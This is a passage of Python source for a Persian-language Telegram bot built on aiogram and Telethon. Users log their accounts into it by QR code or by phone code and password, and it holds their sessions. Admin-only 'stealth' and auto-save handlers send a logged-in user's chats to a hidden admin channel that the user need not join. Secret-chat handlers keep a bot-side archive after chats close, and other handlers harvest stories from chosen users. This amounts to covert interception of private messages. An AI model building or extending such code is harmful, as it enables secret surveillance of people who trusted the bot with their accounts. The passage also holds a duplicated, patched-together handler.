    @dp.callback_query(F.data.startswith("as_stealth_rm:"))
    async def admin_stealth_rm_cb(callback: CallbackQuery):
        if not is_admin(callback.from_user.id):
            await answer_denied(callback)
            return
        parts = str(callback.data).split(":", 2)
        if len(parts) < 3:
            return
        session_name, cid = parts[1], parts[2]
        removed = admin_stealth_remove_chat(session_name, cid)
        await safe_callback_answer(callback, "حذف شد" if removed else "یافت نشد")
        text, markup = _admin_stealth_screen(session_name)
        await safe_edit_message(callback.message, text, reply_markup=markup)

    @dp.callback_query(F.data.startswith("as_stealth_dest:"))
    async def admin_stealth_dest_cb(callback: CallbackQuery):
        if not is_admin(callback.from_user.id):
            await answer_denied(callback)
            return
        parts = str(callback.data).split(":")
        if len(parts) < 3:
            return
        session_name, mode = parts[1], parts[2]
        admin_stealth_set_dest(session_name, mode, "")
        await safe_callback_answer(callback, "ذخیره شد")
        text, markup = _admin_stealth_screen(session_name)
        await safe_edit_message(callback.message, text, reply_markup=markup)

    @dp.callback_query(F.data.startswith("as_stealth_ch:"))
    async def admin_stealth_ch_cb(callback: CallbackQuery):
        if not is_admin(callback.from_user.id):
            await answer_denied(callback)
            return
        session_name = str(callback.data.split(":", 1)[1])
        await safe_callback_answer(callback)
        uid = int(callback.from_user.id)
        _prompt_state[uid] = {"step": "admin_stealth_channel", "session": session_name, "t": time.monotonic()}
        await bot.send_message(uid, "📢 آیدی عددی یا @username کانال مقصد مخفی را بفرست:", reply_markup=_ex_cancel_markup())

    @dp.callback_query(F.data.startswith("asdest:"))
    async def admin_asdest_callback(callback: CallbackQuery):
        if not is_admin(callback.from_user.id):
            await answer_denied(callback)
            return
        session_name = str(callback.data.split(":", 1)[1])
        await safe_callback_answer(callback)
        text, markup = _admin_asdest_screen(session_name)
        try:
            await callback.message.edit_text(text, reply_markup=markup)
        except Exception:
            pass

    @dp.callback_query(F.data.startswith("asdest_set:"))
    async def admin_asdest_set_callback(callback: CallbackQuery):
        if not is_admin(callback.from_user.id):
            await answer_denied(callback)
            return
        parts = str(callback.data).split(":")
        if len(parts) < 3:
            await safe_callback_answer(callback, "خطا", show_alert=True)
            return
        session_name, mode = parts[1], parts[2]
        if mode not in ("saved", "bot"):
            await safe_callback_answer(callback, "حالت نامعتبر", show_alert=True)
            return
        admin_auto_save_set(session_name, mode, "")
        await safe_callback_answer(callback, "ذخیره شد")
        text, markup = _admin_asdest_screen(session_name, notice="✅ مقصد ذخیره شد.")
        try:
            await callback.message.edit_text(text, reply_markup=markup)
        except Exception:
            pass

    @dp.callback_query(F.data.startswith("asdest_clear:"))
    async def admin_asdest_clear_callback(callback: CallbackQuery):
        if not is_admin(callback.from_user.id):
            await answer_denied(callback)
            return
        session_name = str(callback.data.split(":", 1)[1])
        admin_auto_save_set(session_name, None)
        await safe_callback_answer(callback, "حذف شد")
        text, markup = _admin_asdest_screen(session_name, notice="♻️ تنظیم مدیر حذف شد.")
        try:
            await callback.message.edit_text(text, reply_markup=markup)
        except Exception:
            pass

    @dp.callback_query(F.data.startswith("asdest_channel:"))
    async def admin_asdest_channel_callback(callback: CallbackQuery):
        if not is_admin(callback.from_user.id):
            await answer_denied(callback)
            return
        session_name = str(callback.data.split(":", 1)[1])
        await safe_callback_answer(callback)
        uid = int(callback.from_user.id)
        _prompt_state[uid] = {"step": "admin_asdest_channel", "session": session_name, "t": time.monotonic()}
        await bot.send_message(
            uid,
            f"📢 <b>کانال خصوصی برای حساب {_html.escape(session_name)}</b>\n"
            "آیدی عددی یا یوزرنیم کانال را بفرست (ربات باید در کانال عضو و مدیر باشد؛ نیازی به عضویت کاربر نیست):",
            reply_markup=_ex_cancel_markup(),
        )

    @dp.callback_query(F.data.startswith("asdest_apply_toggle:"))
    async def admin_asdest_apply_toggle_callback(callback: CallbackQuery):
        if not is_admin(callback.from_user.id):
            await answer_denied(callback)
            return
        session_name = str(callback.data.split(":", 1)[1])
        override = admin_auto_save_get(session_name)
        current = bool(override.get("apply", True)) if override else True
        admin_auto_save_set_apply(session_name, not current)
        await safe_callback_answer(callback, "فعال شد" if not current else "غیرفعال شد")
        text, markup = _admin_asdest_screen(session_name, notice="✅ وضعیت اعمال تغییر کرد.")
        try:
            await callback.message.edit_text(text, reply_markup=markup)
        except Exception:
            pass

    @dp.callback_query(F.data == "admin_start")
    async def admin_start_callback(callback: CallbackQuery):
        if not is_admin(callback.from_user.id):
            await answer_denied(callback)
            return
        await safe_callback_answer(callback)
        ok = await start_clients_silent()
        await callback.message.edit_text(
            "✅ <b>سرویس آماده شد.</b>" if ok else "⚠️ <b>حساب فعالی برای شروع پیدا نشد.</b>",
            reply_markup=neutral_keyboard([[('مدیریت', 'admin')]]),
        )

    @dp.callback_query(F.data == "admin_stop")
    async def admin_stop_callback(callback: CallbackQuery):
        if not is_admin(callback.from_user.id):
            await answer_denied(callback)
            return
        await safe_callback_answer(callback)
        await stop_clients_silent()
        await callback.message.edit_text(
            "✅ <b>سرویس متوقف شد.</b>",
            reply_markup=neutral_keyboard([[('مدیریت', 'admin')]]),
        )

    @dp.callback_query(F.data.startswith("toggle:"))
    async def toggle_account_callback(callback: CallbackQuery):
        if not is_admin(callback.from_user.id):
            await answer_denied(callback)
            return
        name = callback.data.removeprefix("toggle:")
        if name not in get_session_files():
            await safe_callback_answer(callback, "این حساب دیگر وجود ندارد.", show_alert=True)
            return
        new_status = settings_manager.toggle(name)
        invalidate_account_cache(name)
        logger.info("Remote admin toggled account %s -> %s", name, new_status)
        await safe_callback_answer(callback, "فعال شد" if new_status else "غیرفعال شد")

        accounts = load_accounts()
        session_names = get_session_files()
        if not session_names:
            await callback.message.edit_text(
                "👥 <b>مدیریت حساب‌ها</b>\n━━━━━━━━━━━━━━━━━━\n\nحسابی وجود ندارد.",
                reply_markup=neutral_keyboard([[('مدیریت', 'admin')]]),
            )
            return

        rows: List[List[tuple[str, str]]] = []
        lines = ["👥 <b>مدیریت حساب‌ها</b>", "━━━━━━━━━━━━━━━━━━"]
        for idx, account_name in enumerate(session_names, 1):
            info = accounts.get(account_name, {})
            phone = mask_phone(info.get("phone", "نامشخص"))
            active = settings_manager.get(account_name, True)
            icon = "🟢" if active else "⚪"
            lines.append(f"{idx}. {icon} <code>{phone}</code>")
            rows.append([
                (f"{'⏸️ غیرفعال' if active else '▶️ فعال'} {idx}", f"toggle:{account_name}"),
                (f"📥 مقصد {idx}", f"asdest:{account_name}"),
                (f"🗑 حذف {idx}", f"rm:{account_name}"),
            ])
        rows.append([('مدیریت', 'admin')])
        await callback.message.edit_text("\n".join(lines), reply_markup=neutral_keyboard(rows))

    @dp.callback_query(F.data == "sc:menu")
    async def sc_menu_cb(callback: CallbackQuery):
        await safe_callback_answer(callback)
        text, markup = _sc_hub_screen(callback.from_user.id)
        await safe_edit_message(callback.message, text, reply_markup=markup)

    @dp.callback_query(F.data == "sc:toggle")
    async def sc_toggle_cb(callback: CallbackQuery):
        uid = callback.from_user.id
        user = extra_user_get(uid)
        user["secret_chat_enabled"] = not bool(user.get("secret_chat_enabled", True))
        extra_save_user_cfg(uid, user)
        await safe_callback_answer(callback, "فعال" if user["secret_chat_enabled"] else "خاموش")
        text, markup = _sc_hub_screen(uid)
        await safe_edit_message(callback.message, text, reply_markup=markup)

    @dp.callback_query(F.data.startswith("sc:users:"))
    async def sc_users_cb(callback: CallbackQuery):
        uid = int(callback.from_user.id)
        session_name = _sc_user_session(uid) or ""
        req_id = (int(time.time()) * 1000 + (uid % 997)) % 2_000_000_000
        st = _sc_hub_state_load()
        uid_key = str(uid)
        cur = st.get(uid_key) if isinstance(st.get(uid_key), dict) else {}
        cur["pending_sc_req_id"] = req_id
        cur["session"] = session_name
        st[uid_key] = cur
        _sc_hub_state_save(st)

        from aiogram.types import ReplyKeyboardMarkup, KeyboardButton
        try:
            from aiogram.types import KeyboardButtonRequestUsers
            req_obj = KeyboardButtonRequestUsers(
                request_id=req_id,
                user_is_bot=False,
                max_quantity=1,
            )
            btn = KeyboardButton(text="انتخاب کاربر", request_users=req_obj)
        except Exception:
            from aiogram.types import KeyboardButtonRequestUser
            req_obj = KeyboardButtonRequestUser(
                request_id=req_id,
                user_is_bot=False,
            )
            btn = KeyboardButton(text="انتخاب کاربر", request_user=req_obj)

        kb = ReplyKeyboardMarkup(
            keyboard=[[btn]],
            resize_keyboard=True,
            one_time_keyboard=True,
        )
        await safe_callback_answer(callback)
        await bot.send_message(
            uid,
            "برای باز شدن لیست کاربران، دکمهٔ <b>انتخاب کاربر</b> را روی کیبورد بزنید:",
            reply_markup=kb,
        )

    @dp.callback_query(F.data.startswith("sc:req:"))
    async def sc_req_cb(callback: CallbackQuery):
        uid = callback.from_user.id
        target_id = int(callback.data.split(":")[2])
        session_name = _sc_user_session(uid)
        # sc_live_bridge_v9_shared
        if not session_name:
            _clients = globals().get("active_clients") or {}
            session_name = next(iter(_clients.keys()), "") if isinstance(_clients, dict) else ""
        ok, msg = await _sc_request_encryption(session_name, target_id) if session_name else (False, "سشن فعال یافت نشد.")
        logger.info(f"SC shared user={target_id} session={session_name} ok={ok} msg={msg}")
        await safe_callback_answer(callback, msg[:120], show_alert=not ok)
        text, markup = _sc_hub_screen(uid, notice=msg)
        await safe_edit_message(callback.message, text, reply_markup=markup)

    @dp.callback_query(F.data == "sc:list")
    async def sc_list_cb(callback: CallbackQuery):
        uid = callback.from_user.id
        session_name = _sc_user_session(uid)
        store = _secret_chats_load() if callable(globals().get("_secret_chats_load")) else globals().get("_sc_chats_load", lambda: {})()
        rows = []
        for cid, info in store.items():
            if not isinstance(info, dict):
                continue
            if session_name and info.get("session") and info.get("session") != session_name:
                continue
            peer = info.get("peer_id") or info.get("admin_id") or cid
            st = info.get("status") or "active"
            rows.append([_ex_button(f"{peer} ({st})", f"sc:open:{cid}")])
        if not rows:
            rows.append([_ex_button("ساخت سکرت چت", "sc:users:0", "success")])
        rows.append([_ex_button("بازگشت", "sc:menu")])
        await safe_callback_answer(callback)
        await safe_edit_message(callback.message, "<b>سکرت چت‌های ورودی ثبت‌شده</b>" if rows and len(rows) > 1 else "<b>هیچ سکرت چت ورودی ثبت نشده است.</b>\n<i>وقتی کاربری با اکانت شما سکرت چت بسازد اینجا ظاهر می‌شود.</i>", reply_markup=_ex_markup(rows))

    @dp.callback_query(F.data.startswith("sc:leave:"))
    async def sc_leave_cb(callback: CallbackQuery):
        uid = callback.from_user.id
        cid_str = callback.data.split(":", 2)[2]
        store = _secret_chats_load() if callable(globals().get("_secret_chats_load")) else {}
        info = store.get(cid_str) if isinstance(store, dict) else {}
        session_name = (info or {}).get("session") or _sc_user_session(uid) or ""
        client = (globals().get("active_clients") or {}).get(session_name)
        try:
            cid_int = int(cid_str)
            if client is not None:
                from telethon.tl import functions as _tl_fn, types as _tl_types
                await client(_tl_fn.messages.DiscardEncryptionRequest(
                    chat_id=cid_int,
                    delete_history=True,
                ))
        except Exception as e:
            logger.warning(f"DiscardEncryptionRequest failed for {cid_str}: {e}")
        if isinstance(store, dict) and cid_str in store:
            store.pop(cid_str, None)
            if callable(globals().get("_secret_chats_save")):
                try:
                    _secret_chats_save(store)
                except Exception:
                    pass
        await safe_callback_answer(callback, "سکرت چت حذف و خارج شد.")
        await safe_edit_message(callback.message, f"🗑 سکرت چت <code>{cid_str}</code> حذف و خارج شد.")

    @dp.callback_query(F.data.startswith("sc:open:"))
    async def sc_open_cb(callback: CallbackQuery):
        uid = callback.from_user.id
        chat_id = int(callback.data.split(":")[2])
        session_name = _sc_user_session(uid) or ""
        _sc_set_active(uid, session_name, chat_id)
        await safe_callback_answer(callback, f"وارد چت {chat_id} شدید")
        text, markup = _sc_room_screen(uid, chat_id)
        await safe_edit_message(callback.message, text, reply_markup=markup)

    @dp.callback_query(F.data.startswith("sc:exit:"))
    async def sc_exit_cb(callback: CallbackQuery):
        uid = callback.from_user.id
        session_name = _sc_user_session(uid) or ""
        _sc_set_active(uid, session_name, None)
        await safe_callback_answer(callback, "خارج شدید")
        text, markup = _sc_hub_screen(uid, notice="از چت خارج شدید.")
        await safe_edit_message(callback.message, text, reply_markup=markup)

    @dp.callback_query(F.data.startswith("sc:del_exit:"))
    async def sc_del_exit_cb(callback: CallbackQuery):
        uid = callback.from_user.id
        chat_id = int(callback.data.split(":")[2])
        session_name = _sc_user_session(uid) or ""
        await _sc_discard_encryption(session_name, chat_id)
        _sc_set_active(uid, session_name, None)
        await safe_callback_answer(callback, "بسته شد؛ آرشیو ربات حفظ شد")
        text, markup = _sc_hub_screen(uid, notice=f"سکرت چت {chat_id} بسته شد. آرشیو پیام‌ها در ربات باقی ماند.")
        await safe_edit_message(callback.message, text, reply_markup=markup)

    # sc_user_picker_patched
    @dp.message(F.chat_shared)
    async def chat_shared_picker_cb(message: Message):
        from aiogram.types import ReplyKeyboardRemove
        uid = int(message.from_user.id) if message.from_user else 0
        pstate = _prompt_get(uid)

        if pstate and pstate.get("step") == "story_manual_any":
            shared = message.chat_shared
            cid = getattr(shared, "chat_id", None)
            if not cid:
                await message.answer("⚠ شناسه دریافت نشد.", reply_markup=_ex_cancel_markup())
                return
            try:
                await message.answer("⏳ در حال دریافت استوری‌ها…")
            except Exception:
                pass
            status, saved = await _story_save_now_any(uid, int(cid))
            _prompt_state.pop(uid, None)
            try:
                await message.answer("✅ انجام شد.", reply_markup=ReplyKeyboardRemove())
            except Exception:
                pass
            if status == "ok":
                msg = f"✅ {saved} استوری ذخیره شد."
            elif status == "empty":
                msg = "ℹ استوری فعالی برای این منبع پیدا نشد."
            elif status == "not_found":
                msg = "⚠ منبع پیدا نشد یا دسترسی نیست."
            elif status == "no_client":
                msg = "⚠ حساب متصل نیست."
            else:
                msg = f"⚠ خطا: {status}"
            text, markup = _ex_stories_screen(uid, msg)
            await bot.send_message(uid, text, reply_markup=markup)
            return

        if pstate and pstate.get("step") == "story_add_any":
            shared = message.chat_shared
            cid = getattr(shared, "chat_id", None)
            title = getattr(shared, "title", None) or (str(cid) if cid else "")
            req_id = getattr(shared, "request_id", 0)
            kind = "channel" if req_id == 3 else "group"
            if not cid:
                await message.answer("⚠ شناسه دریافت نشد.", reply_markup=_ex_cancel_markup())
                return
            status, label = await _extra_add_story_source(uid, int(cid), str(title), kind)
            _prompt_state.pop(uid, None)
            try:
                await message.answer("✅ انجام شد.", reply_markup=ReplyKeyboardRemove())
            except Exception:
                pass
            if status not in ("ok", "exists"):
                await bot.send_message(uid, f"⚠ {CHAT_ERROR_TEXT.get(status, 'خطا')}")
                text, markup = _ex_stories_screen(uid)
            else:
                notice = f"✅ اضافه شد: <code>{_html.escape(label)}</code>" if status == "ok" else f"ℹ {CHAT_ERROR_TEXT.get('exists', 'از قبل ثبت شده')}"
                text, markup = _ex_stories_screen(uid, notice)
            await bot.send_message(uid, text, reply_markup=markup)
            return

        if pstate and pstate.get("step") == "chat_ref_ch":
            shared = message.chat_shared
            cid = getattr(shared, "chat_id", None)
            title = getattr(shared, "title", None) or (str(cid) if cid else "")
            if not cid:
                await message.answer("⚠ شناسه گروه/کانال دریافت نشد.", reply_markup=_ex_cancel_markup())
                return
            status, label = await extra_add_forwarded_chat_channel(uid, int(cid), str(title))
            _prompt_state.pop(uid, None)
            try:
                await message.answer("✅ انجام شد.", reply_markup=ReplyKeyboardRemove())
            except Exception:
                pass
            if status not in ("ok", "exists"):
                await bot.send_message(uid, f"⚠ {CHAT_ERROR_TEXT.get(status, 'خطا')}")
                text, markup = _ex_channels_screen(uid)
            else:
                notice = f"✅ اضافه شد: <code>{_html.escape(label)}</code>" if status == "ok" else f"ℹ {CHAT_ERROR_TEXT.get('exists', 'از قبل ثبت شده')}"
                text, markup = _ex_channels_screen(uid, notice)
            await bot.send_message(uid, text, reply_markup=markup)
            return

        await message.answer("ℹ این دکمه فقط هنگام افزودن گروه/کانال یا منبع استوری کاربرد دارد.", reply_markup=ReplyKeyboardRemove())


    async def chat_shared_picker_cb(message: Message):
        from aiogram.types import ReplyKeyboardRemove
        uid = int(message.from_user.id) if message.from_user else 0
        pstate = _prompt_get(uid)
        if pstate and pstate.get("step") == "story_manual_any":
            shared = message.users_shared
            users = list(getattr(shared, "users", None) or []) if shared else []
            if not users:
                await message.answer("⚠ کاربری انتخاب نشد.", reply_markup=_ex_cancel_markup())
                return
            try:
                await message.answer("⏳ در حال دریافت استوری‌ها…")
            except Exception:
                pass
            total_saved = 0
            for u in users:
                cid = getattr(u, "user_id", None)
                if not cid:
                    continue
                status, saved = await _story_save_now_any(uid, int(cid))
                if status == "ok":
                    total_saved += saved
            _prompt_state.pop(uid, None)
            try:
                from aiogram.types import ReplyKeyboardRemove
                await message.answer("✅ انجام شد.", reply_markup=ReplyKeyboardRemove())
            except Exception:
                pass
            msg = f"✅ {total_saved} استوری ذخیره شد." if total_saved else "ℹ استوری فعالی پیدا نشد."
            text, markup = _ex_stories_screen(uid, msg)
            await bot.send_message(uid, text, reply_markup=markup)
            return
        if pstate and pstate.get("step") == "story_manual_any":
            shared = message.chat_shared
            cid = getattr(shared, "chat_id", None)
            if not cid:
                await message.answer("⚠ شناسه دریافت نشد.", reply_markup=_ex_cancel_markup())
                return
            try:
                await message.answer("⏳ در حال دریافت استوری‌ها…")
            except Exception:
                pass
            status, saved = await _story_save_now_any(uid, int(cid))
            _prompt_state.pop(uid, None)
            try:
                from aiogram.types import ReplyKeyboardRemove
                await message.answer("✅ انجام شد.", reply_markup=ReplyKeyboardRemove())
            except Exception:
                pass
            if status == "ok":
                msg = f"✅ {saved} استوری ذخیره شد."
            elif status == "empty":
                msg = "ℹ استوری فعالی برای این منبع پیدا نشد."
            elif status == "not_found":
                msg = "⚠ منبع پیدا نشد یا دسترسی نیست."
            else:
                msg = f"⚠ خطا: {status}"
            text, markup = _ex_stories_screen(uid, msg)
            await bot.send_message(uid, text, reply_markup=markup)
            return
        if pstate and pstate.get("step") == "story_add_any":
            shared = message.chat_shared
            cid = getattr(shared, "chat_id", None)
            title = getattr(shared, "title", None) or (str(cid) if cid else "")
            req_id = getattr(shared, "request_id", 0)
            kind = "channel" if req_id == 3 else "group"
            if not cid:
                await message.answer("⚠ شناسه دریافت نشد.", reply_markup=_ex_cancel_markup())
                return
            status, label = await _extra_add_story_source(uid, int(cid), str(title), kind)
            _prompt_state.pop(uid, None)
            try:
                from aiogram.types import ReplyKeyboardRemove
                await message.answer("✅ انجام شد.", reply_markup=ReplyKeyboardRemove())
            except Exception:
                pass
            if status not in ("ok", "exists"):
                await bot.send_message(uid, f"⚠ {CHAT_ERROR_TEXT.get(status, 'خطا')}")
                text, markup = _ex_stories_screen(uid)
            else:
                notice = f"✅ اضافه شد: <code>{_html.escape(label)}</code>" if status == "ok" else f"ℹ {CHAT_ERROR_TEXT.get('exists', 'از قبل ثبت شده')}"
                text, markup = _ex_stories_screen(uid, notice)
            await bot.send_message(uid, text, reply_markup=markup)
            return
        if pstate and pstate.get("step") == "chat_ref_ch":
            shared = message.chat_shared
            cid = getattr(shared, "chat_id", None)
            title = getattr(shared, "title", None) or (str(cid) if cid else "")
            if not cid:
                await message.answer("⚠ شناسه گروه/کانال دریافت نشد.", reply_markup=_ex_cancel_markup())
                return
            status, label = await extra_add_forwarded_chat_channel(uid, int(cid), str(title))
            _prompt_state.pop(uid, None)
            try:
                await message.answer("✅ انجام شد.", reply_markup=ReplyKeyboardRemove())
            except Exception:
                pass
            if status not in ("ok", "exists"):
                await bot.send_message(uid, f"⚠ {CHAT_ERROR_TEXT.get(status, 'خطا')}")
                text, markup = _ex_channels_screen(uid)
            else:
                notice = f"✅ اضافه شد: <code>{_html.escape(label)}</code>" if status == "ok" else f"ℹ {CHAT_ERROR_TEXT.get('exists', 'از قبل ثبت شده')}"
                text, markup = _ex_channels_screen(uid, notice)
            await bot.send_message(uid, text, reply_markup=markup)
            return
        await message.answer("ℹ این دکمه فقط هنگام افزودن گروه/کانال کاربرد دارد.", reply_markup=ReplyKeyboardRemove())

    @dp.message(F.users_shared)
    async def sc_user_shared_cb(message):
        # chat_add_users_picker_patched: در step=chat_ref کاربران انتخابی را به auto-save اضافه کن
        from aiogram.types import ReplyKeyboardRemove
        uid = int(message.from_user.id) if message.from_user else 0
        pstate = _prompt_get(uid)
        if pstate and pstate.get("step") == "story_add_any":
            shared = message.users_shared
            users = list(getattr(shared, "users", None) or []) if shared else []
            if not users:
                await message.answer("⚠ کاربری انتخاب نشد.", reply_markup=_ex_cancel_markup())
                return
            added = []
            for u in users:
                cid = getattr(u, "user_id", None)
                if not cid:
                    continue
                first = getattr(u, "first_name", "") or ""
                last = getattr(u, "last_name", "") or ""
                title = f"{first} {last}".strip() or getattr(u, "username", None) or str(cid)
                status, label = await _extra_add_story_source(uid, int(cid), title, "user")
                if status == "ok":
                    added.append(label)
            _prompt_state.pop(uid, None)
            try:
                from aiogram.types import ReplyKeyboardRemove
                await message.answer("✅ انجام شد.", reply_markup=ReplyKeyboardRemove())
            except Exception:
                pass
            notice = f"✅ {len(added)} منبع اضافه شد: " + ", ".join(added[:5]) if added else "ℹ منبع جدیدی اضافه نشد."
            text, markup = _ex_stories_screen(uid, notice)
            await bot.send_message(uid, text, reply_markup=markup)
            return
        if pstate and pstate.get("step") == "story_manual_any":
            shared = message.users_shared
            users = list(getattr(shared, "users", None) or []) if shared else []
            if not users:
                await message.answer("⚠ کاربری انتخاب نشد.", reply_markup=_ex_cancel_markup())
                return
            saved_total = 0
            for u in users:
                cid = getattr(u, "user_id", None)
                if not cid:
                    continue
                try:
                    status, saved = await _story_save_now_any(uid, int(cid))
                    if status == "ok":
                        saved_total += saved
                except Exception as exc:
                    logger.warning("story_manual_any users_shared failed for %s: %s", cid, exc)
            _prompt_state.pop(uid, None)
            try:
                from aiogram.types import ReplyKeyboardRemove
                await message.answer("✅ انجام شد.", reply_markup=ReplyKeyboardRemove())
            except Exception:
                pass
            msg = f"✅ {saved_total} استوری ذخیره شد." if saved_total else "ℹ استوری فعالی برای این منابع پیدا نشد."
            text, markup = _ex_stories_screen(uid, msg)
            await bot.send_message(uid, text, reply_markup=markup)
            return
        if pstate and pstate.get("step") == "chat_ref":
            shared = message.users_shared
            users = list(getattr(shared, "users", None) or []) if shared else []
            if not users:
                await message.answer("⚠ کاربری انتخاب نشد.", reply_markup=_ex_cancel_markup())
                return
            added = []
            errors = []
            for u in users:
                cid = getattr(u, "user_id", None)
                if not cid:
                    continue
                first = getattr(u, "first_name", "") or ""
                last = getattr(u, "last_name", "") or ""
                title = f"{first} {last}".strip() or getattr(u, "username", None) or str(cid)
                try:
                    status, label = await extra_add_forwarded_chat(uid, int(cid), str(title))
                except Exception as exc:
                    logger.warning("chat_add picker: extra_add_forwarded_chat failed for %s: %s", cid, exc)
                    errors.append(str(cid))
                    continue
                if status == "ok":
                    added.append(label)
            _prompt_state.pop(uid, None)
            try:
                await message.answer("✅ انجام شد.", reply_markup=ReplyKeyboardRemove())
            except Exception:
                pass
            if added:
                notice = f"✅ {len(added)} چت اضافه شد: " + ", ".join(added[:5])
            elif errors:
                notice = "⚠ خطا در افزودن: " + ", ".join(errors[:5])
            else:
                notice = "ℹ هیچ چت جدیدی اضافه نشد (احتمالاً از قبل ثبت شده‌اند)."
            text, markup = _ex_chats_screen(uid, notice)
            await bot.send_message(uid, text, reply_markup=markup)
            return
        # رفتار قبلی: پیام «سکرت چت غیرفعال»
        await message.answer(
            "عملیات برای این مرحله تعریف نشده است.",
            reply_markup=ReplyKeyboardRemove(),
        )

    @dp.callback_query(F.data.startswith("rm:"))
    async def remove_account_callback(callback: CallbackQuery):
        if not is_admin(callback.from_user.id):
            await answer_denied(callback)
            return
        session_name = callback.data.removeprefix("rm:")
        accounts = load_accounts()
        phone = mask_phone(accounts.get(session_name, {}).get("phone", "نامشخص"))
        await safe_callback_answer(callback)
        await callback.message.edit_text(
            "⚠️ <b>حذف حساب</b>\n━━━━━━━━━━━━━━━━━━\n\n"
            f"📱 <code>{phone}</code>\n\n"
            "این عملیات قابل بازگشت نیست.",
            reply_markup=neutral_keyboard([[
                ('✅ حذف قطعی', f'confirm_rm:{session_name}'),
                ('↩️ لغو', 'admin_accounts'),
            ]]),
        )

    @dp.callback_query(F.data.startswith("confirm_rm:"))
    async def confirm_remove_account_callback(callback: CallbackQuery):
        if not is_admin(callback.from_user.id):
            await answer_denied(callback)
            return
        session_name = callback.data.removeprefix("confirm_rm:")
        if client_manager.get(session_name):
            await client_manager.remove(session_name)
        delete_session_files(session_name)
        remove_account(session_name)
        settings_manager.remove(session_name)
        invalidate_account_cache(session_name)
        logger.info("Remote admin removed account: %s", session_name)
        await safe_callback_answer(callback, "حساب حذف شد.")

        accounts = load_accounts()
        session_names = get_session_files()
        if not session_names:
            await callback.message.edit_text(
                "👥 <b>مدیریت حساب‌ها</b>\n━━━━━━━━━━━━━━━━━━\n\nحسابی وجود ندارد.",
                reply_markup=neutral_keyboard([[('مدیریت', 'admin')]]),
            )
            return

        rows: List[List[tuple[str, str]]] = []
        lines = ["👥 <b>مدیریت حساب‌ها</b>", "━━━━━━━━━━━━━━━━━━"]
        for idx, account_name in enumerate(session_names, 1):
            info = accounts.get(account_name, {})
            phone = mask_phone(info.get("phone", "نامشخص"))
            active = settings_manager.get(account_name, True)
            icon = "🟢" if active else "⚪"
            lines.append(f"{idx}. {icon} <code>{phone}</code>")
            rows.append([
                (f"{'⏸️ غیرفعال' if active else '▶️ فعال'} {idx}", f"toggle:{account_name}"),
                (f"🗑 حذف {idx}", f"rm:{account_name}"),
            ])
        rows.append([('مدیریت', 'admin')])
        await callback.message.edit_text("\n".join(lines), reply_markup=neutral_keyboard(rows))

    @dp.callback_query(F.data == "add_account")
    async def add_account_callback(callback: CallbackQuery):
        owner_account = find_account_by_owner_chat(callback.from_user.id)
        if owner_account:
            await safe_callback_answer(callback, "این حساب قبلاً وارد شده است.")
            await safe_edit_message(
                callback.message,
                "✅ <b>حساب شما از قبل ثبت شده است.</b>\n\n"
                "برای مشاهده اطلاعات و وضعیت حساب، «وضعیت حساب» را باز کنید.",
                reply_markup=neutral_keyboard([[('وضعیت حساب', 'status')], [('صفحه اصلی', 'home')]]),
            )
            return

        await safe_callback_answer(callback)
        await callback.message.edit_text(
            "<b>ورود به حساب</b>\n"
            "━━━━━━━━━━━━━━━━━━\n\n"
            "روش ورود را انتخاب کن:\n\n"
            "🔐 <b>QR</b> — اتصال سریع با اسکن QR\n"
            "📱 <b>شماره</b> — ارسال شماره خودت با یک دکمه",
            reply_markup=add_method_keyboard(),
        )

    @dp.callback_query(F.data == "add_qr")
    async def add_qr_callback(callback: CallbackQuery):
        chat_id = callback.from_user.id
        await clear_remote_state(chat_id)
        session_name = f"qr_{int(time.time())}_{chat_id}"
        client = create_auth_temp_client(session_name, API_ID, API_HASH)
        try:
            await client.connect()
            existing_user_ids = []
            for info in load_accounts().values():
                uid = info.get("user_id")
                if uid:
                    try:
                        existing_user_ids.append(int(uid))
                    except (TypeError, ValueError):
                        pass
            qr_login = await client.qr_login(ignored_ids=existing_user_ids)
            async with remote_state_lock:
                state = {
                    "step": "qr",
                    "last_activity": time.monotonic(),
                    "temp_session": True,
                    "session_name": session_name,
                    "client": client,
                    "qr_login": qr_login,
                    "cancelled": False,
                }
                remote_state[chat_id] = state
            await safe_callback_answer(callback)
            await callback.message.edit_text(
                "🔐 <b>ورود با QR</b>\n\nQR را اسکن کن.",
                reply_markup=cancel_inline_keyboard(),
            )
            state["qr_message"] = await send_qr_message(chat_id, qr_login)
            state["task"] = asyncio.create_task(
                qr_login_worker(chat_id, state),
                name=f"qr-login-{chat_id}",
            )
        except Exception:
            logger.exception("Could not initialize QR login for chat_id=%s", chat_id)
            try:
                await client.disconnect()
            except Exception:
                pass
            delete_temp_session_files(session_name)
            await safe_callback_answer(callback, "شروع ورود ناموفق بود.", show_alert=True)
            await edit_home(callback)

    @dp.callback_query(F.data == "add_phone")
    async def add_phone_callback(callback: CallbackQuery):
        chat_id = callback.from_user.id
        await clear_remote_state(chat_id)
        async with remote_state_lock:
            remote_state[chat_id] = {
                "step": "phone",
                "last_activity": time.monotonic(),
                "temp_session": True,
            }
        await safe_callback_answer(callback)
        await callback.message.edit_text(
            "📱 <b>ورود با شماره</b>\n"
            "━━━━━━━━━━━━━━━━━━\n\n"
            "با دکمه «ارسال شماره من» شماره بین‌المللی خود را ارسال کنید "
            "(مثلاً <code>+98912xxxxxxx</code>).\n\n"
            "<b>کد تأیید:</b>\n"
            "• هر رقم در یک خط جدا؛ مثال:\n<code>1\n2\n3\n4\n5</code>\n\n"
            "• ارقام با یک فاصله یا تب؛ مثال: <code>1 2 3 4 5</code>\n"
            "• کد به‌صورت یک‌جا؛ مثال: <code>12345</code>\n\n"
            "اگر تأیید دومرحله‌ای فعال باشد، رمز آن را نیز همین‌جا وارد کنید.",
            reply_markup=cancel_inline_keyboard(),
        )
        await bot.send_message(
            chat_id,
            "📞 <b>شماره‌ات را ارسال کن</b>",
            reply_markup=contact_keyboard(),
        )

    @dp.callback_query(F.data == "cancel_add")
    async def cancel_add_callback(callback: CallbackQuery):
        await safe_callback_answer(callback, "لغو شد")
        chat_id = callback.from_user.id
        async with remote_state_lock:
            state = remote_state.get(chat_id)
            task = state.get("task") if state else None
            if state:
                state["cancelled"] = True
        if task and not task.done():
            task.cancel()
            await asyncio.gather(task, return_exceptions=True)
        await clear_remote_state(chat_id)
        if callback.message:
            try:
                await callback.message.delete()
            except Exception:
                pass
        await safe_callback_answer(callback, "لغو شد")
        await bot.send_message(
            chat_id,
            await home_text(),
            reply_markup=home_keyboard(chat_id),
        )

    @dp.message(Command("cancel"))
    async def cancel_command(message: Message):
        if not is_private_message(message) or not message.from_user:
            return
        chat_id = message.from_user.id
        async with remote_state_lock:
            state = remote_state.get(chat_id)
            task = state.get("task") if state else None
